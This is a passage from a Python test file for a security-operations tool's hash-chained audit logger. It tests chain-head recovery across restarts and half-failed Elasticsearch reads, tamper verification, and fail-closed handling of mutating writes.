    isinstance check read it as a non-conforming double: ``{}``, "no chained
    record to find", genesis. Against a live grid that meant EVERY process
    restart renumbered the chain from seq 0 on top of the existing records, and
    every verify thereafter reported TAMPER — no outage required. The restart
    test above stayed green throughout because its double returns plain dicts,
    the one response shape production never sends.
    """

    class _RealShapeES(_CapturingES):
        async def search(self, *, index: str, body: dict[str, Any]) -> Any:
            resp = await super().search(index=index, body=body)
            resp["_shards"] = {"total": 1, "successful": 1, "skipped": 0, "failed": 0}
            return ObjectApiResponse(body=resp, meta=None)  # type: ignore[arg-type]

    es = _RealShapeES()
    logger1 = _logger_with(es, settings_kratos)
    for i in range(3):
        await logger1.log_kind("s", "tool_call", {"i": i})
    assert [d["seq"] for d in es.docs] == [0, 1, 2]

    # Simulated restart: recovery reads the head through the real response type.
    logger2 = _logger_with(es, settings_kratos)
    await logger2.log_kind("s", "tool_call", {"i": 3})

    assert [d["seq"] for d in es.docs] == [0, 1, 2, 3]
    assert es.docs[3]["prev_hash"] == es.docs[2]["hash"]
    ok, broken = verify_chain(es.docs)
    assert ok is True
    assert broken is None


# =====================================================================
# Half-read head recovery — never a stale head, never a genesis restart
# =====================================================================
#
# Head recovery reads the audit index through the raw ``_client`` handle, so
# the wrapper's partial-read guard never runs on it: an index whose shards are
# half down still answers 200, carrying only what the surviving shards held.
# Taken at face value that either resumes the chain from a STALE seq (the true
# head sat on the dead shards) or restarts it at genesis (the surviving shards
# showed nothing) — and both write duplicate seqs INTO the index, so every
# verify thereafter reports TAMPER, permanently, for a one-time outage. The
# logger now refuses a half-read head the same way the verifier refuses a
# half-read page, and falls back on its documented fail policy: drop the
# best-effort record, abort a fail-closed mutating one, keep the head unknown
# so the next write retries recovery.


def _half_read(hits: list[dict[str, Any]]) -> dict[str, Any]:
    """An ES 200 for a half-read index: 2 of 4 shards failed, ``hits`` carries
    only what the surviving shards held, and the outage is visible nowhere but
    ``_shards``."""
    return {
        "took": 3,
        "timed_out": False,
        "_shards": {
            "total": 4,
            "successful": 2,
            "skipped": 0,
            "failed": 2,
            "failures": [
                {
                    "shard": 0,
                    "index": "soc-ai-audit-2026.01.01",
                    "reason": {
                        "type": "no_shard_available_action_exception",
                        "reason": "no shard available",
                    },
                }
            ],
        },
        "hits": {"hits": hits},
    }


class _HalfReadableES(_CapturingES):
    """A ``_CapturingES`` whose ``search`` can serve a canned half-read page.

    While ``half_read`` is set it is returned as-is (the outage); set it back
    to None to heal the grid, after which ``search`` serves the true head WITH
    explicit clean shard metadata — so the healthy side of these tests
    exercises the ``_shards``-present parse, not just the absent-metadata shape
    the rest of this file's doubles produce.
    """

    def __init__(self) -> None:
        super().__init__()
        self.half_read: dict[str, Any] | None = None

    async def search(self, *, index: str, body: dict[str, Any]) -> dict[str, Any]:
        if self.half_read is not None:
            return self.half_read
        resp = await super().search(index=index, body=body)
        resp["_shards"] = {"total": 4, "successful": 4, "skipped": 0, "failed": 0}
        return resp


@pytest.mark.asyncio
async def test_half_read_head_recovery_never_adopts_a_stale_head(
    settings_kratos: Settings,
) -> None:
    """A restart against a half-read index must not resume the chain mid-stream.

    The surviving shards' newest record can be an OLD one — here seq 1, while
    the true head (seq 4) sits on the shards that did not answer. Adopting it
    stamps the next write with a seq the index already holds. The honest move
    is the documented drop policy: audit loss over a corrupted chain, head kept
    unknown, true head recovered when the grid heals.
    """
    es = _HalfReadableES()
    logger1 = _logger_with(es, settings_kratos)
    for i in range(5):
        await logger1.log_kind("s", "tool_call", {"i": i})
    assert [d["seq"] for d in es.docs] == [0, 1, 2, 3, 4]

    # Restart mid-outage: recovery sees a half-read page whose top hit is stale.
    logger2 = _logger_with(es, settings_kratos)
    es.half_read = _half_read([{"_source": es.docs[1]}])
    await logger2.log_kind("s", "tool_call", {"i": "during outage"})

    # Dropped, not stamped with a reused seq 2.
    assert [d["seq"] for d in es.docs] == [0, 1, 2, 3, 4]

    # The grid heals: the next write recovers the TRUE head and continues.
    es.half_read = None
    await logger2.log_kind("s", "tool_call", {"i": "after outage"})
    assert [d["seq"] for d in es.docs] == [0, 1, 2, 3, 4, 5]
    ok, broken = verify_chain(es.docs)
    assert ok is True
    assert broken is None


@pytest.mark.asyncio
async def test_half_read_head_recovery_never_restarts_at_genesis(
    settings_kratos: Settings,
) -> None:
    """A half-read page that shows ZERO records is not a fresh deployment.

    The empty page came off the surviving shards; the chain lives on the ones
    that did not answer. Falling back to genesis renumbers every future record
    from 0 on top of the existing trail — the duplicate-seq shape verify-chain
    reports as tampered forever after.
    """
    es = _HalfReadableES()
    logger1 = _logger_with(es, settings_kratos)
    for i in range(3):
        await logger1.log_kind("s", "tool_call", {"i": i})
    assert [d["seq"] for d in es.docs] == [0, 1, 2]

    logger2 = _logger_with(es, settings_kratos)
    es.half_read = _half_read([])
    await logger2.log_kind("s", "tool_call", {"i": "during outage"})

    # No genesis restart: no second seq-0 record was written.
    assert [d["seq"] for d in es.docs] == [0, 1, 2]

    es.half_read = None
    await logger2.log_kind("s", "tool_call", {"i": "after outage"})
    assert [d["seq"] for d in es.docs] == [0, 1, 2, 3]
    ok, broken = verify_chain(es.docs)
    assert ok is True
    assert broken is None


@pytest.mark.asyncio
async def test_half_read_head_recovery_fail_closed_aborts_mutating_write(
    settings_kratos: Settings,
) -> None:
    """Fail-closed holds when it is the chain HEAD that cannot be trusted.

    A mutating write gates an SO state change on its audit record. With the
    head unrecoverable from a half-read index, writing means guessing a seq —
    so under ``audit_fail_closed`` the action aborts exactly as it does when
    the index write itself fails, and the analyst retries once the grid heals.
    """
    settings = settings_kratos.model_copy(update={"audit_fail_closed": True})
    es = _HalfReadableES()
    logger1 = _logger_with(es, settings)
    await logger1.log_kind("s", "tool_call", {"i": 0})

    logger2 = _logger_with(es, settings)
    es.half_read = _half_read([])
    with pytest.raises(AuditWriteError):
        await logger2.log_kind("s", "tool_call", {"tool": "ack_alert"}, mutating=True)
    assert [d["seq"] for d in es.docs] == [0]


@pytest.mark.asyncio
async def test_half_read_reread_after_unacknowledged_write_keeps_known_head(
    settings_kratos: Settings,
) -> None:
    """The head-uncertain re-read treats a half-read like a failed re-read.

    After a write whose bound expired, the head is re-read before the next
    record is stamped. A half-read page there can show a STALE top hit, and
    adopting it walks the chain backwards — strictly worse than the one
    ambiguous seq the re-read set out to recover from. The established stance
    for a re-read that could not answer is to keep the last known head and
    warn; a half-read gets the same.
    """
    es = _HalfReadableES()
    logger = _logger_with(es, settings_kratos)
    for i in range(5):
        await logger.log_kind("s", "tool_call", {"i": i})
    assert [d["seq"] for d in es.docs] == [0, 1, 2, 3, 4]

    # A write's outcome went unclassified (its bound expired mid-flight), so
    # the head must be re-read — against a grid that is half-read at that
    # moment, with a stale newest record on the surviving shards.
    logger._head_uncertain = True
    es.half_read = _half_read([{"_source": es.docs[1]}])
    await logger.log_kind("s", "tool_call", {"i": "after expiry"})

    # Continued from the KEPT head (seq 4) — not from the stale seq 1.
    assert [d["seq"] for d in es.docs] == [0, 1, 2, 3, 4, 5]
    ok, broken = verify_chain(es.docs)
    assert ok is True
    assert broken is None


@pytest.mark.asyncio
async def test_windowed_verify_skips_genesis_boundary(settings_kratos: Settings) -> None:
    """A mid-stream window (what ``days=N`` returns on an old deployment) is not a
    tamper. ``expect_genesis=False`` leaves the first record's boundary linkage
    UNVERIFIED instead of forcing the genesis prev_hash; the default full-scan mode
    still flags a missing head (seq>0 first record with a non-genesis prev_hash)."""
    es = _CapturingES()
    logger = _logger_with(es, settings_kratos)
    for i in range(10):
        await logger.log_kind("s", "tool_call", {"i": i})

    window = es.docs[6:]  # seqs 6..9 — exactly what a days= filter hands back

    # Default (full-scan) mode forces the genesis check → false 'tamper' at seq 6.
    ok_full, broken_full = verify_chain(window)
    assert ok_full is False
    assert broken_full == 6

    # Windowed mode: boundary is UNVERIFIED, not tampered → intact.
    ok_win, broken_win = verify_chain(window, expect_genesis=False)
    assert ok_win is True
    assert broken_win is None


def test_compute_hash_is_order_independent() -> None:
    """Canonicalisation makes the digest independent of dict insertion order."""
    a = {"seq": 1, "payload": {"x": 1, "y": 2}, "kind": "tool_call"}
    b = {"kind": "tool_call", "payload": {"y": 2, "x": 1}, "seq": 1}
    assert compute_hash(a, "ff" * 32) == compute_hash(b, "ff" * 32)


# =====================================================================
# Fail-closed for mutating writes
# =====================================================================


@pytest.mark.asyncio
async def test_mutating_write_fail_closed_aborts(settings_kratos: Settings) -> None:
    """audit_fail_closed=True: a mutating audit write that fails raises."""
    settings = settings_kratos.model_copy(update={"audit_fail_closed": True})
    es = _CapturingES(fail=True)
    logger = _logger_with(es, settings)

    with pytest.raises(AuditWriteError):
        await logger.log_kind("s", "tool_call", {"tool": "ack_alert"}, mutating=True)


@pytest.mark.asyncio
async def test_mutating_write_fail_open_when_setting_off(
    settings_kratos: Settings,
) -> None:
    """audit_fail_closed=False: a mutating audit failure is swallowed (fail-open)."""
    settings = settings_kratos.model_copy(update={"audit_fail_closed": False})
    es = _CapturingES(fail=True)
    logger = _logger_with(es, settings)

    # Must NOT raise.
    await logger.log_kind("s", "tool_call", {"tool": "ack_alert"}, mutating=True)


@pytest.mark.asyncio
async def test_read_write_stays_fail_open_even_with_fail_closed(
    settings_kratos: Settings,
) -> None:
    """A non-mutating (read/triage) audit failure never raises, even fail-closed."""
    settings = settings_kratos.model_copy(update={"audit_fail_closed": True})
    es = _CapturingES(fail=True)
    logger = _logger_with(es, settings)

    # mutating defaults to False — must NOT raise even though audit_fail_closed.
    await logger.log_kind("s", "alert_context", {"x": 1})


@pytest.mark.asyncio
async def test_dropped_write_warning_names_the_event_type_and_the_seq(
    settings_kratos: Settings, caplog: pytest.LogCaptureFixture
) -> None:
    """The fail-open warning names the event type and the seq, in plain sentences.

    The old line, "audit log write failed (event dropped): ...", held an aside
    in parentheses and no event type. An operator could not tell which account
    action lost its record (review 2026-12-13). The new line has the form of
    the other warnings of the logger, for example the one of a write that did
    not answer.
    """
    settings = settings_kratos.model_copy(update={"audit_fail_closed": False})
    logger = _logger_with(_CapturingES(fail=True), settings)

    with caplog.at_level(logging.WARNING, logger="soc_ai.audit.logger"):
        await logger.log_kind("accounts", "user_password_reset", {"user_id": 1})

    dropped = [
        r.getMessage()
        for r in caplog.records
        if r.name == "soc_ai.audit.logger" and r.levelno == logging.WARNING
    ]
    assert dropped == [
        "An audit write failed, so soc-ai drops the record. The event type is "
        "user_password_reset, and the seq is 0. Reason: ES down"
    ]


@pytest.mark.asyncio
async def test_fail_closed_does_not_advance_chain_head(settings_kratos: Settings) -> None:
    """A failed mutating write must not consume a seq — the chain stays unbroken
    when ES recovers."""
    settings = settings_kratos.model_copy(update={"audit_fail_closed": True})
    es = _CapturingES()
    logger = _logger_with(es, settings)

    await logger.log_kind("s", "tool_call", {"i": 0})  # seq 0 OK
    es.fail = True
    with pytest.raises(AuditWriteError):
        await logger.log_kind("s", "tool_call", {"i": 1}, mutating=True)  # fails
    es.fail = False
    await logger.log_kind("s", "tool_call", {"i": 2})  # should be seq 1, not 2

    assert [d["seq"] for d in es.docs] == [0, 1]
    ok, broken = verify_chain(es.docs)
    assert ok is True
    assert broken is None


def test_auto_ack_is_a_valid_audit_kind() -> None:
    """Regression: ``maybe_auto_ack_fp`` records the unattended ack as an audit
    event with ``kind="auto_ack"`` and the WebUI reads it back to badge an alert
    as auto-acked. When ``"auto_ack"`` was missing from the ``AuditKind`` Literal,
    every auto-ack failed audit validation (silently caught) so no record ever
    landed and the badge never showed. Constructing the event must not raise.
    """
    ev = AuditEvent(
        session_id="auto-ack:abc",
        user="auto-ack",
        kind="auto_ack",
        payload={"es_id": "abc", "success": True},
    )
    assert ev.kind == "auto_ack"
